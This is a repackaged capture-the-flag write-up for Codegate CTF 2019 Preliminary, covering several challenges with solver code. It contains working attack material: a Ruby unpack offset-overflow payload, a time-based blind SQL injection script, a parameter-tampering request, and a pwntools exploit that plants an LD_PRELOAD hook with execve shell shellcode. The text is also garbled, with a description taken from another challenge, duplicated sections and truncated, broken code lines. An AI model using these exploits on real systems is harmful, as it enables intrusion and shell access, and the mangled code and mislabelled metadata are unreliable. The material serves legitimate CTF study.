# Codegate CTF 2019 Preliminary

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8F5F72ED48B9286B`
> Repository: balsn/ctf_writeup
> Original path: 20190126-codegatectf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190126-codegatectf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 20190126 Codegatectf
**Difficulty:** 

## Description

Simple ascii 85 encoding. Just decode the string and we got the flag: Let the hacking begins ~

## Concept

Simple ascii 85 encoding. Just decode the string and we got the flag: Let the hacking begins ~

## Objective

Reproduce the documented solution for Codegate CTF 2019 Preliminary and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- algo_auth
- mini converter
- Rich Project
- Result

## Tools

netcat, python, pwntools, strings, file

## Phases

### analysis: algo_auth

kaibro Easy algorithm problem we can use DFS to bruteforce the answer. Here is my algorithm code(C++): After solving 100 stages, I got this message: @@@@@ Congratz! Your answers are an answer But this is not flag. In every stage, we can get a number of smallest path sum. And this value will not change in different connections. So I try to convert the numbers(ascii code) to characters in every stages, and I got this base64 string: RkxBRyA6IGcwMG9vT09kX2owQiEhIV9fX3VuY29tZm9ydDRibGVfX3MzY3VyaXR5X1

```cpp
#include 
using namespace std;

int best = 1e8;
int mx[7][7];

void dfs(int x, int y, int val) {

    if(val + mx[x][y] > best) return;

    if(x == 6) 
        best = min(best, val + mx[x][y]);
    if(x > 6 || x  6 || y  6 || (x == 6 && y  6)) 
            best = min(val, best);
        return;
    }

    dfs(x + 1, y, val + mx[x][y]);
    dfs(x, y - 1, val + mx[x][y]);
    dfs(x, y + 1, val + mx[x][y]);

}

int main() {
    ios_base::sync_with_stdio(0);
    for(int i = 0; i > mx[j][i];

    for(int i = 0; i < 7; ++i)
        dfs(0, i, 0);

    cout << best << endl;

    return 0;
}
```

### analysis: mini converter

kaibro The problem is on puts input.unpack("C*#{input}.length") It put input to the string of unpack method So we can control the result of unpack to leak flag. In Ruby unpack format, @ can skip to the offset given by the length argument If we assign a large positive number to it, the number will overflow to negative number. Then we can leak previous content, including the flag. Payload: nc {target_ip} 12137 | strings | grep flag and then paste @18446744073708410316A1150000, 1 repeatedly.

```bash
nc {target_ip} 12137 | strings | grep flag
@18446744073708410316A1150000
1

$(cflags)  -fPIC
 $(DEFS) $(cppflags)
$(cxxflags)
DEFS) $(cppflags)
cflags
cppflags
cxxflags
optflags
debugflags
warnflags
strict_warnflags
flags

@18446744073708410316A1150000
1

flag
flag
$(optflags) $(debugflags) $(warnflags)
flag = "<REDACTED_FLAG>"
```

### analysis: Rich Project

bookgin, kaibro After scanning, I found: http://{target_ip}/robots.txt But the zip file has an unknown password, and there is a file ZIP PASS = MASTER_PW in it. So we need to find the MASTER's password first. And then I found a SQL Injection in the register page. (http://{target_ip}/?p=reg) The point of SQL Injection is on ac parameter. If we input '||sleep(10)||'1 on ac, it will sleep 10 seconds. So I guess the SQL query may look like INSERT INTO xxx VALUES ('id', 'pw', 'ac') (after input

```python
import requests
import random
import time

while True:
    sql = raw_input(":")

    res = ''
    for tl in range(30):
        l = 20
        r = 140
        while l {}, sleep(2),1)=1||'1".format(sql, tl+1, m)
            t1 = int(time.time())
            req = requests.post("http://{target_ip}/?p=reg", data={'id':'kaizzzbro666'+str(random.randint(1,500)),'pw':'kaibro', 'ac':ac})
            # print r.text
            t2 = int(time.time())

            if t2 - t1 >= 2:
                l = m + 1
            else:
                r = m
```

**Expected:** User-agent : *
Disallow: /top_secret.zip
Disallow: /
...
user(): db_manager@localhost
database(): userdata
version(): 5.7.25-0ubuntu0.18.04.2

### analysis: Result

there is two tables in the userdata db: users id pw ac user_wallet And we found a user MASTER with password master and ac master, but this is fake user lol. There is another user admin with password hacker and ac ADMIN_ACC0UNTS. After login as admin, we can view the TOP SECRET now: so the password of zip file is D0_N0T_RE1E@5E_0THER5. I found there is a logic vulnerabilty in reserv.php after code review. we can assign arbitrary number to $_POST['amount'] in reserv.php, and it will update the amo

Documented artifact:
They are manipulating the price of coins!! 
How can this be? When I knew that, I decided to expose that.
Fortunately, I have a MASTER PASSWORD (not flag). It is..

'D0_N0T_RE1E@5E_0THER5'
Also, they have set up evidence to not be searched(googling). 
If you read this message, please found evidence and expose it.

### analysis: Result (command 2)

there is two tables in the userdata db: users id pw ac user_wallet And we found a user MASTER with password master and ac master, but this is fake user lol. There is another user admin with password hacker and ac ADMIN_ACC0UNTS. After login as admin, we can view the TOP SECRET now: so the password of zip file is D0_N0T_RE1E@5E_0THER5. I found there is a logic vulnerabilty in reserv.php after code review. we can assign arbitrary number to $_POST['amount'] in reserv.php, and it will update the amo

Documented artifact:
http://{target_ip}/?p=reserv
code=D0_N0T_RE1E@5E_0THER5&date=2019-01-29&amount=1000000000

### analysis: PyProt3ct

limbo We were given the challenge's source code ( python ). By checking the source code, we know that play.py is responsible for the flag checking logic. However it's been obfuscated: We have to recover the flag checking logic manually. Here's the de-obfuscated version ( pseudo-code ): We can see that it's just some bit rotation and some xor/add operations. Just write a script and recover the flag: flag: d34dPY27

```python
def O0O0OOO00OO00O000(OOOO0OOOO000OO000):
    O00OOOOOO000OOO00=2001
    OOO0OOOOOOO0O00O0=2002
    O0O00000000OO0OO0=OOOO0OOOO000OO000[O00OOOOOO000OOO00]
    O0O00000000OO0OO0=O0O00000000OO0OO0.decode("utf-8")
    OOOOO0OOO0OOO0O0O=OOOO0OOOO000OO000[OOO0OOOOOOO0O00O0]
    OOOOO0OOO0OOO0O0O=OOOOO0OOO0OOO0O0O.decode("utf-8")
    OOOOO0OOO0OOO0O0O=int(OOOOO0OOO0OOO0O0O)
...............................
```

### analysis: PyProt3ct (command 2)

limbo We were given the challenge's source code ( python ). By checking the source code, we know that play.py is responsible for the flag checking logic. However it's been obfuscated: We have to recover the flag checking logic manually. Here's the de-obfuscated version ( pseudo-code ): We can see that it's just some bit rotation and some xor/add operations. Just write a script and recover the flag: flag: d34dPY27

```python
#!/usr/bin/env python

def do(x):
    a = x >> 32
    a ^= 0xffc2bdec
    a += 0xffc2bdec
    a &= 0xffffffff

    b = x & 0xffffffff
    b ^= 0xffc2bdec
    b += 0xffc2bdec
    b &= 0xffffffff

    c = ((b > 7) | d) & 0xffffffffffffffff

flag = raw_input("flag:").strip()
now = int("0x" + flag.encode('hex'), 16)

for _ in xrange(0x7f):
    now = do(now)

print(hex(now))
assert now == 0xd274a5ce60ef2dca
```

### analysis: PyProt3ct (command 3)

limbo We were given the challenge's source code ( python ). By checking the source code, we know that play.py is responsible for the flag checking logic. However it's been obfuscated: We have to recover the flag checking logic manually. Here's the de-obfuscated version ( pseudo-code ): We can see that it's just some bit rotation and some xor/add operations. Just write a script and recover the flag: flag: d34dPY27

```python
#!/usr/bin/env python

def undo(x):
    c = ((x > 57))&0xffffffffffffffff
    b = ((((c >> 32)&0xffffffff)-0xffc2bdec)&0xffffffff)^0xffc2bdec
    a = (((c&0xffffffff)-0xffc2bdec)&0xffffffff)^0xffc2bdec
    return ((a << 32) | b)&0xffffffffffffffff

now = 0xd274a5ce60ef2dca
for _ in xrange(0x7f):
    now = undo(now)

print(hex(now)) # hex string of the flag
print(hex(now)[2:-1:].decode('hex')) # unhex the string to get the flag
```

### analysis: KingMaker

yuawn The binary will xor the opcodes of some functions dynamically, we can find out the key by xor it with predictable opcodes. patch.py: After some reversing..... find_solution.py: flag.py:

```python
#!/usr/bin/env python

s = open( 'KingMaker' ).read()
new = open( './KingMaker.patched' , 'w+' )

k = [ 'lOv3' , 'D0l1' , 'HuNgRYT1m3' , 'F0uRS3aS0n' , 'T1kT4kT0Kk' ]

p = [
    (0x330f,0xf0,1) , (0x33ff,0x1e,1) , (0x341d,0xf0,1) , (0x32c0,0x1e,1) , (0x32de,0x31,1) , (0x3197,0x129,1) , (0x30d4,0xc3,1),
    (0x2D55,0xfa,2) , (0x2c25,0x112,2) , (0x2d37,0x1e,2) , (0x27e9,0x44,2) , (0x29b9,0xe6,2) , (0x2b2b,0xfa,2) , (0x271c,0xcd,2) , (0x28b5,0xe6,2) , (0x299b,0x1e,2) , (0x2a9f,0x4e,2) , (0x2aed,0x3e,2),
    (0x282d,0x44,2) , (0x2871,0x44,2),
    (0x20e2,0x18d,3) , (0x201f,0xc3,3),
    (0x1b0a,0xf0,4) , (0x19f2,0xfa,4) , (0x1aec,0x1e,4) , (0x192c,0xa8,4) , (0x19d4,0x1e,4) , (0x16d0,0xc3,4),
    (0x11BB,0x131,5) , (0xf25,0xDC,5) , (0x108b,0x130,5) , (0xde7,0x120,5) , (0xf07,0x1e,5) , (0x1001,0x1e,5) , (0x101f,0x4e,5) , (0x106d,0x1e,5) , (0xC8C,0x15B,5)
]
p.sort( key=lambda x:x[0] )

ss = ''
now = 0
for i , l , kn in p:
    ss += s[now:i]
    for j in xrange( l ):
        ss += chr( ord( s[ i + j ] ) ^ ord( k[ kn - 1 ][j % len( k[ kn - 1 ] )] ) )
    now = i + l

ss += s[now:]

new.write(ss)
new.close()
```

### analysis: KingMaker (command 2)

yuawn The binary will xor the opcodes of some functions dynamically, we can find out the key by xor it with predictable opcodes. patch.py: After some reversing..... find_solution.py: flag.py:

```python
#!/usr/bin/env python
import itertools

init = [(0,1,1,2,0)]
a = [(2,0,0,1,0),(2,0,1,0,0),(2,0,2,1,0)]
b = [(0,0,1,0,2),(0,-1,0,0,-1),(0,2,0,0,0)]
c = [(-1,0,-1,1,0),(1,1,0,0,0),(1,2,0,0,0)]
d = [(1,1,0,2,0),(1,1,1,2,0),(1,1,1,1,2),(1,2,2,1,2)]
e = [(0,0,1,1,0),(0,-1,2,0,0),(0,-1,1,1,0)]
f = [(1,-1,-1,2,2),(0,0,0,0,0),(1,0,0,0,1)]
g = [(0,1,1,1,0),(0,1,0,0,0)]
h = [(-1,0,0,1,1),(0,0,1,2,1),(0,0,0,2,2)]

for i in itertools.product( init , a , b , c , d , e , f , g , h ):
    found = 1
    for j in xrange( 5 ):
        sum = 0
        for k in i:
            sum += k[j]
        if sum != 5:
            found = 0
    if found:
        print i
        break
```

### analysis: KingMaker (command 3)

yuawn The binary will xor the opcodes of some functions dynamically, we can find out the key by xor it with predictable opcodes. patch.py: After some reversing..... find_solution.py: flag.py:

```python
#!/usr/bin/env python
from pwn import *

# He_C@N'T_see_the_f0rest_foR_TH3_TRee$

host , port = '{target_ip}' , 13152
y = remote( host , port )

#ori = '\x55\x48\x89\xe5'
#enc = '\x39\x07\xff\xd6'
#key1 = ''.join( chr( ord(ori[_]) ^ ord(enc[_]) ) for _ in xrange(4) )
#key1 = 'lOv3'
```

### analysis: cg_casino

yuawn, Billy, limbo, tens Use stack overflow to overwrite the environ on the stack, so that we can use /proc/self/environ to control the content of file. Upload hook.so. hook.S: Overwrite LD_PRELOAD in environ with ./hook.so, trigger system("/usr/bin/clear") in slot_machine function. getenv() will called by /usr/bin/clear, and be hooked on to our shellcode. flag.py:

```python
#!/usr/bin/env python
from pwn import *

# <REDACTED_FLAG>

context.arch = 'amd64'
host , port = '{target_ip}' , 6677

def put( voucher ):
    y.sendlineafter( '6) exit' , '1' )
    y.sendlineafter( 'input voucher :' , voucher )

def mer( fromm ):
    y.sendlineafter( '6) exit' , '2' )
    y.sendlineafter( 'input old voucher :' , fromm )

def lot( a ):
    y.sendlineafter( '6) exit' , '3' )
    for i in a:
        y.sendline( i )

def slot():
    y.sendlineafter( '6) exit' , '5' )
    y.sendlineafter( 'press any key' , '' )

'''
maps
mem
stack
environ
'''

while True:
    y = remote( host , port )

    slot()
    p = [ '1' , '+' , '+' , '1' , '+' , '1' , '1' , '1'  ]
    lot( p )

    y.recvuntil( '===================' )
    y.recvuntil( '===================\n' )
    stk = int( y.recvuntil( ' :' )[:-2] )
    y.recvline()
    stk += int( y.recvuntil( ' :' )[:-2] )  %s' % hex( stk ) )

    env = (( stk + 0x2000 ) & 0xfffffffff000) + 0x273
    info( 'environ -> %s' % hex( env ) )

    p = flat(
        0, stk + 0x110,
        0, 0,
        0, 0,
        1, stk + 0x1169, # argv
        0, env , # envp
        env + 0x42, 0,
    ).ljust( 0xc0 , '\x00' )

    hook = open( './hook.so' ).read().replace( '\n' , '\x00' )

    hook_so = 'ho0o0o0o0o0o0o0o0o0o0o0o0o0o0k'
    version = '.00'
    put( hook_so + version )

    mer( ('/proc/self/environ'.rjust( 0x20 , '/' ) + '\x00' * ( 0xd0 - 0x20 ) + p).ljust( env - stk - 0x70, '\x00' ) + hook )

    try:
        y.sendlineafter( '6) exit' , '6' )
        y.close()
        success( 'Upload hook.so succeed!' )
        break
    except:
        y.close()

y = remote( host , port )

slot()
p = [ '1' , '+' , '+' , '1' , '+' , '1' , '1' , '1'  ]
lot( p )

y.recvuntil( '===================' )
y.recvuntil( '===================\n' )
stk = int( y.recvuntil( ' :' )[:-2] )
y.recvline()
stk += int( y.recvuntil( ' :' )[:-2] )  %s' % hex( stk ) )

mer( ('a' * 0x40 + "LD_PRELOAD=./" + hook_so + version ).ljust( 0x128 , '\x00' ) + p64( stk + 0xb0 ) + p64( 0 ) ) 

y.sendlineafter( '>' , '5' )
y.sendlineafter( 'press any key' , '7' ) # hooked !

y.sendline( 'cat ../f*' )

y.interactive()
```

**Expected:** ; nasm -f elf64 hook.S -o hook.o && ld --shared hook.o -o hook.so
; ubuntu 16.04 GNU ld (GNU Binutils for Ubuntu) 2.26.1
[BITS 64]
	global getenv:function
	section .text
getenv:
	mov rax, 0x68732f6e69622f
	push rax
	mov rdi, rsp
	xor esi, esi
	push 0x3b
	pop rax
	cdq
	syscall

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20190126-codegatectf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190126-codegatectf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
